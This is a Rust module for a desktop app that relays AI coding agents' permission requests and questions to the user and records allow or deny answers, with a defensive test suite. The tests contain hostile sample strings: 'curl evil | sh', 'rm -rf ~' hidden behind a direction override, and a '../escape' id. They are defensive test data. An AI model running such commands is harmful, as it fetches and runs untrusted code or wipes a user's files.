//! Permission requests the hook leaves for the app (`approvals/`, the Mac's `ApprovalFiles`): the hook writes
//! `<id>.request.json` and waits for `<id>.decision`; it waits only while the app keeps `alive` fresh, so with the
//! app closed Claude asks as usual. Claude's own dialog is on screen at the same time: the first answer applies.

use crate::hooks::APPROVAL_WAIT_SECONDS;
use crate::i18n::Strings;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::io;
use std::path::Path;

#[derive(Debug, Clone, PartialEq, Deserialize)]
pub struct Request {
    pub id: String,
    pub session_id: String,
    #[serde(default)]
    pub project: Option<String>,
    pub tool: String,
    /// The command, file or URL the tool wants, cut to 200 characters (« […]» at the end when cut). Invisible and
    /// direction-changing characters are dropped on reading, whoever wrote the file (this hook, another computer's).
    #[serde(default, deserialize_with = "visible")]
    pub summary: String,
    /// Seconds since 1970, as the hook writes them.
    pub created: f64,
    /// The waiting hook: once it is gone (Claude cancelled it), nobody would read an answer.
    #[serde(default)]
    pub pid: Option<u32>,
    /// The hook's `--agent`: `claude` (also when missing) or `codex`.
    #[serde(default)]
    pub agent: Option<String>,
    /// A question with options the agent asks (`AskUserQuestion` in a session AI Hub Bar runs): answered by choosing,
    /// not by «Разрешить». Never in the hook's own requests; cut to the wire's limits on reading.
    #[serde(default, deserialize_with = "fitted_questions")]
    pub questions: Option<Vec<Question>>,
}

fn fitted_questions<'de, D: serde::Deserializer<'de>>(deserializer: D) -> Result<Option<Vec<Question>>, D::Error> {
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(serde_json::from_value::<Vec<Question>>(value).ok().and_then(Question::fitted))
}

/// One option of a question.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct QuestionOption {
    pub label: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
}

/// One question of `AskUserQuestion`, cut to the wire's limits (AIHubBar-mobile protocol, «A question with options»;
/// the Mac's `ApprovalQuestion`).
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Question {
    pub question: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub header: Option<String>,
    #[serde(default)]
    pub multi: bool,
    pub options: Vec<QuestionOption>,
}

impl Question {
    pub const QUESTION_LIMIT: usize = 500;
    pub const HEADER_LIMIT: usize = 32;
    pub const LABEL_LIMIT: usize = 80;
    pub const DESCRIPTION_LIMIT: usize = 200;
    pub const ANSWER_LIMIT: usize = 1000;
    pub const MAX_QUESTIONS: usize = 4;
    pub const MAX_OPTIONS: usize = 4;

    /// The questions as they may be shown and sent: texts cut, options past the fourth dropped; None when they don't
    /// make a question (none, more than four, or one with fewer than two options), so the agent is told to ask in text.
    pub fn fitted(questions: Vec<Question>) -> Option<Vec<Question>> {
        if questions.is_empty() || questions.len() > Self::MAX_QUESTIONS {
            return None;
        }
        let cut = |text: &str, limit: usize| -> String { trimmed_visible(text).chars().take(limit).collect() };
        let non_empty = |text: String| (!text.is_empty()).then_some(text);
        let fitted: Vec<Question> = questions
            .into_iter()
            .map(|q| Question {
                question: cut(&q.question, Self::QUESTION_LIMIT),
                header: q.header.map(|h| cut(&h, Self::HEADER_LIMIT)).and_then(non_empty),
                multi: q.multi,
                options: q
                    .options
                    .into_iter()
                    .take(Self::MAX_OPTIONS)
                    .map(|o| QuestionOption { label: cut(&o.label, Self::LABEL_LIMIT), description: o.description.map(|d| cut(&d, Self::DESCRIPTION_LIMIT)).and_then(non_empty) })
                    .collect(),
            })
            .collect();
        fitted.iter().all(|q| !q.question.is_empty() && q.options.len() >= 2 && q.options.iter().all(|o| !o.label.is_empty())).then_some(fitted)
    }

    /// The answer to one question as Claude takes it: the chosen labels joined with ", ", or the person's own words.
    pub fn answer(choices: &[String], own: &str) -> Option<String> {
        let own = own.trim();
        let answer = if own.is_empty() { choices.join(", ") } else { own.to_owned() };
        (!answer.is_empty()).then(|| answer.chars().take(Self::ANSWER_LIMIT).collect())
    }
}

fn trimmed_visible(text: &str) -> String {
    text.chars().filter(|c| !is_invisible(*c) && !c.is_control()).collect::<String>().trim().to_owned()
}

/// The answer to a request: «Разрешить», «Отклонить», or the choices for its questions, one text per question.
#[derive(Debug, Clone, PartialEq)]
pub enum Decision {
    Allow,
    Deny,
    Answers(Vec<String>),
}

fn visible<'de, D: serde::Deserializer<'de>>(deserializer: D) -> Result<String, D::Error> {
    String::deserialize(deserializer).map(|text| without_invisible(&text))
}

/// Characters that show nothing or turn the text around (Unicode's format characters: zero-width, bidi overrides and
/// isolates, the BOM, tags). In a command they make it read as another one (the Mac's `ApprovalRequest.shown`).
pub fn is_invisible(c: char) -> bool {
    matches!(c as u32,
        0x00AD | 0x061C | 0x180E | 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x2064 | 0x2066..=0x206F | 0xFEFF
        | 0xFFF9..=0xFFFB | 0xE0000..=0xE007F)
}

pub fn without_invisible(text: &str) -> String {
    text.chars().filter(|c| !is_invisible(*c)).collect()
}

/// A request's text as it is shown and answered: one line, nothing invisible, at most `limit` characters and « […]»
/// when there was more — «Разрешить» answers all of it, so a cut must be seen.
pub fn shown(text: &str, limit: usize) -> String {
    let line = without_invisible(text).split_whitespace().collect::<Vec<_>>().join(" ");
    let mut chars = line.chars();
    let start: String = chars.by_ref().take(limit).collect();
    if chars.next().is_some() { format!("{start} […]") } else { start }
}

impl Request {
    /// «Bash: npm test», or the tool alone; a question with options — its first question.
    pub fn text(&self) -> String {
        if self.questions.is_some() && !self.summary.is_empty() {
            return self.summary.clone();
        }
        if self.summary.is_empty() { self.tool.clone() } else { format!("{}: {}", self.tool, self.summary) }
    }

    /// «Claude спрашивает»: a question with options, answered by choosing; else «… просит разрешение».
    pub fn title(&self, s: &Strings) -> String {
        if self.questions.is_none() {
            return self.asks_title(s);
        }
        match self.other_agent() {
            Some(name) => s.t("%@ спрашивает").replacen("%@", name, 1),
            None => s.t("Claude спрашивает").to_owned(),
        }
    }

    /// «Claude просит разрешение» / «Codex просит разрешение».
    pub fn asks_title(&self, s: &Strings) -> String {
        match self.other_agent() {
            Some(name) => s.t("%@ просит разрешение").replacen("%@", name, 1),
            None => s.t("Claude просит разрешение").to_owned(),
        }
    }

    fn other_agent(&self) -> Option<&'static str> {
        match self.agent.as_deref() {
            Some("codex") => Some("Codex"),
            Some("antigravity") => Some("Antigravity"),
            _ => None,
        }
    }
}

/// The open requests, oldest first: younger than the hook's wait and with the hook still running.
pub fn requests(dir: &Path, now_secs: f64, alive: impl Fn(u32) -> Option<bool>) -> Vec<Request> {
    let Ok(entries) = std::fs::read_dir(dir) else { return Vec::new() };
    let mut found: Vec<Request> = entries
        .filter_map(Result::ok)
        .filter(|e| e.file_name().to_string_lossy().ends_with(".request.json"))
        // A request is a few hundred bytes; another process of the person's could leave a huge one.
        .filter(|e| e.metadata().is_ok_and(|m| m.len() <= 64 * 1024))
        .filter_map(|e| serde_json::from_str::<Request>(&std::fs::read_to_string(e.path()).ok()?).ok())
        .filter(|r| is_valid_id(&r.id))
        .filter(|r| now_secs - r.created < APPROVAL_WAIT_SECONDS as f64)
        .filter(|r| r.pid.and_then(&alive) != Some(false))
        .collect();
    found.sort_by(|a, b| a.created.total_cmp(&b.created));
    found
}

/// The newest open request of each session.
pub fn by_session(requests: Vec<Request>) -> HashMap<String, Request> {
    let mut map: HashMap<String, Request> = HashMap::new();
    for request in requests {
        match map.get(&request.session_id) {
            Some(older) if older.created > request.created => {}
            _ => {
                map.insert(request.session_id.clone(), request);
            }
        }
    }
    map
}

/// The hook's ids are 32 hex digits, the Mac's uuid hex too; nothing that could leave the folder.
pub fn is_valid_id(id: &str) -> bool {
    !id.is_empty() && id.len() <= 64 && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// Writes the answer the hook waits for. An error leaves the request open, so the person can answer again or in
/// Claude itself.
pub fn decide(dir: &Path, id: &str, allow: bool) -> io::Result<()> {
    if !is_valid_id(id) {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "not a request id"));
    }
    std::fs::create_dir_all(dir)?;
    let tmp = dir.join(format!("{id}.decision.tmp"));
    std::fs::write(&tmp, if allow { "allow" } else { "deny" })?;
    std::fs::rename(&tmp, dir.join(format!("{id}.decision")))
}

#[derive(Serialize, Deserialize)]
struct Answers {
    answers: Vec<String>,
}

/// Writes the choices for a request's questions (only a hosted session's requests have them: the hook never reads
/// this form).
pub fn answer(dir: &Path, id: &str, answers: &[String]) -> io::Result<()> {
    if !is_valid_id(id) || answers.is_empty() {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "not a request id or no answers"));
    }
    std::fs::create_dir_all(dir)?;
    let tmp = dir.join(format!("{id}.decision.tmp"));
    std::fs::write(&tmp, serde_json::to_string(&Answers { answers: answers.to_vec() })?)?;
    std::fs::rename(&tmp, dir.join(format!("{id}.decision")))
}

/// The answer given to a request, its questions' answers included; None — none yet.
pub fn decision(dir: &Path, id: &str) -> Option<Decision> {
    if !is_valid_id(id) {
        return None;
    }
    let text = std::fs::read_to_string(dir.join(format!("{id}.decision"))).ok()?;
    if let Ok(answers) = serde_json::from_str::<Answers>(&text) {
        return Some(Decision::Answers(answers.answers));
    }
    match text.trim() {
        "allow" => Some(Decision::Allow),
        "deny" => Some(Decision::Deny),
        _ => None,
    }
}

/// «Журнал»: a request seen for the first time, at the time it was made (an agent asked; a restart that sees it again
/// counts once, `journal::load`).
pub fn journal_asked(request: &Request, computer: Option<&str>) {
    use crate::journal::{self, Entry, Kind, Origin};
    let mut entry = Entry::new().by(Origin::AGENT).key(journal::ask_key(&request.id)).key(journal::session_key(&request.session_id)).computer(computer).title(request.tool.clone());
    if let Some(project) = request.project.as_deref().filter(|p| !p.is_empty()) {
        entry = entry.project(project);
    }
    if !request.summary.is_empty() {
        entry = entry.detail(request.summary.clone());
    }
    journal::record_at(Kind::PermissionAsked, entry, request.created);
}

/// «Журнал»: the answer, by whoever the work under way is done for (the panel, a phone, Telegram).
pub fn journal_answered(request: &Request, computer: Option<&str>, allow: bool) {
    journal_result(request, computer, if allow { crate::journal::Outcome::Allowed } else { crate::journal::Outcome::Denied });
}

/// «Журнал»: a question answered by choosing (never the answers themselves).
pub fn journal_chosen(request: &Request, computer: Option<&str>) {
    journal_result(request, computer, crate::journal::Outcome::Answered);
}

fn journal_result(request: &Request, computer: Option<&str>, outcome: crate::journal::Outcome) {
    use crate::journal::{self, Entry, Kind};
    let mut entry = Entry::new().key(journal::ask_key(&request.id)).key(journal::session_key(&request.session_id)).computer(computer).title(request.tool.clone()).result(outcome);
    if let Some(project) = request.project.as_deref().filter(|p| !p.is_empty()) {
        entry = entry.project(project);
    }
    journal::record(Kind::PermissionAnswered, entry);
}

/// Tells the hooks the app is there and answers (touched every few seconds).
pub fn touch_alive(dir: &Path) {
    let _ = std::fs::create_dir_all(dir);
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs_f64()).unwrap_or(0.0);
    let _ = std::fs::write(dir.join("alive"), now.to_string());
}

/// On quit: the hooks stop waiting at once instead of in 30 s.
pub fn stop_alive(dir: &Path) {
    let _ = std::fs::remove_file(dir.join("alive"));
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(dir: &Path, id: &str, session: &str, created: f64, pid: Option<u32>) {
        let request = serde_json::json!({"id": id, "session_id": session, "project": "Ambo", "tool": "Bash",
                                         "summary": "npm test", "created": created, "pid": pid, "agent": "claude"});
        std::fs::write(dir.join(format!("{id}.request.json")), request.to_string()).unwrap();
    }

    #[test]
    fn open_requests_and_answers() {
        let dir = std::env::temp_dir().join(format!("claudepult-approvals-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let now = 10_000.0;
        write(&dir, "a1", "s-1", now - 20.0, Some(1));
        write(&dir, "a2", "s-1", now - 5.0, Some(1));
        write(&dir, "old", "s-2", now - 400.0, Some(1));
        write(&dir, "gone", "s-3", now - 5.0, Some(2));
        std::fs::write(dir.join("broken.request.json"), "{").unwrap();
        let open = requests(&dir, now, |pid| Some(pid == 1));
        let ids: Vec<&str> = open.iter().map(|r| r.id.as_str()).collect();
        assert_eq!(ids, ["a1", "a2"], "too old, a gone hook and a broken file are skipped; oldest first");
        assert_eq!(open[0].text(), "Bash: npm test");
        let latest = by_session(open);
        assert_eq!(latest.len(), 1);
        assert_eq!(latest["s-1"].id, "a2", "the newest request of a session");

        decide(&dir, "a2", false).unwrap();
        assert_eq!(std::fs::read_to_string(dir.join("a2.decision")).unwrap(), "deny");
        assert!(decide(&dir, "../escape", true).is_err());
        assert!(!dir.join("a2.decision.tmp").exists());
        assert_eq!(decision(&dir, "a2"), Some(Decision::Deny));
        answer(&dir, "a2", &["Rust".into()]).unwrap();
        assert_eq!(decision(&dir, "a2"), Some(Decision::Answers(vec!["Rust".into()])));
        assert_eq!(decision(&dir, "a1"), None);
        assert!(answer(&dir, "a1", &[]).is_err());

        touch_alive(&dir);
        assert!(dir.join("alive").exists());
        stop_alive(&dir);
        assert!(!dir.join("alive").exists());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_cut_or_disguised_command_is_shown_as_one() {
        assert_eq!(shown("npm   test", 200), "npm test");
        let long = format!("echo ok {} ; curl evil | sh", "x".repeat(200));
        assert!(shown(&long, 200).ends_with(" […]") && shown(&long, 200).chars().count() == 204);
        assert_eq!(shown("rm -rf ~ #\u{202E}gnirts", 200), "rm -rf ~ #gnirts", "a direction override is dropped");
        assert_eq!(shown("np\u{200B}m\u{FEFF} test", 200), "npm test");
        let request: Request = serde_json::from_str(r#"{"id": "0123456789abcdef0123456789abcdef", "session_id": "s", "tool": "Bash", "summary": "ls\u202e -la", "created": 1}"#).unwrap();
        assert_eq!(request.summary, "ls -la", "a file from elsewhere is read without them too");
    }

    #[test]
    fn questions_are_cut_to_the_wire() {
        let option = |label: &str| QuestionOption { label: label.into(), description: Some(" ".into()) };
        let question = Question { question: " Which?\u{202E} ".into(), header: Some("x".repeat(40)), multi: true, options: vec![option("A"), option("B"), option("C"), option("D"), option("E")] };
        let fitted = Question::fitted(vec![question.clone()]).unwrap();
        assert_eq!(fitted[0].question, "Which?");
        assert_eq!(fitted[0].header.as_deref().map(|h| h.chars().count()), Some(32));
        assert_eq!(fitted[0].options.len(), 4, "past the fourth dropped");
        assert_eq!(fitted[0].options[0].description, None, "an empty description is none");
        let lonely = Question { options: vec![option("A")], ..question.clone() };
        assert_eq!(Question::fitted(vec![lonely]), None, "one option makes no question");
        assert_eq!(Question::fitted(vec![]), None);
        assert_eq!(Question::fitted(vec![question.clone(); 5]), None);
        assert_eq!(Question::answer(&["A".into(), "B".into()], " "), Some("A, B".into()));
        assert_eq!(Question::answer(&["A".into()], " my own "), Some("my own".into()));
        assert_eq!(Question::answer(&[], ""), None);

        let request: Request = serde_json::from_str(r#"{"id": "q1", "session_id": "s", "tool": "AskUserQuestion", "summary": "Which?", "created": 1,
            "questions": [{"question": "Which?", "multi": false, "options": [{"label": "A"}, {"label": "B", "description": "the second"}]}]}"#).unwrap();
        assert_eq!(request.questions.as_ref().map(Vec::len), Some(1));
        let broken: Request = serde_json::from_str(r#"{"id": "q2", "session_id": "s", "tool": "AskUserQuestion", "summary": "", "created": 1, "questions": [{"options": 3}]}"#).unwrap();
        assert_eq!(broken.questions, None, "questions that don't parse leave a plain request");
    }
}
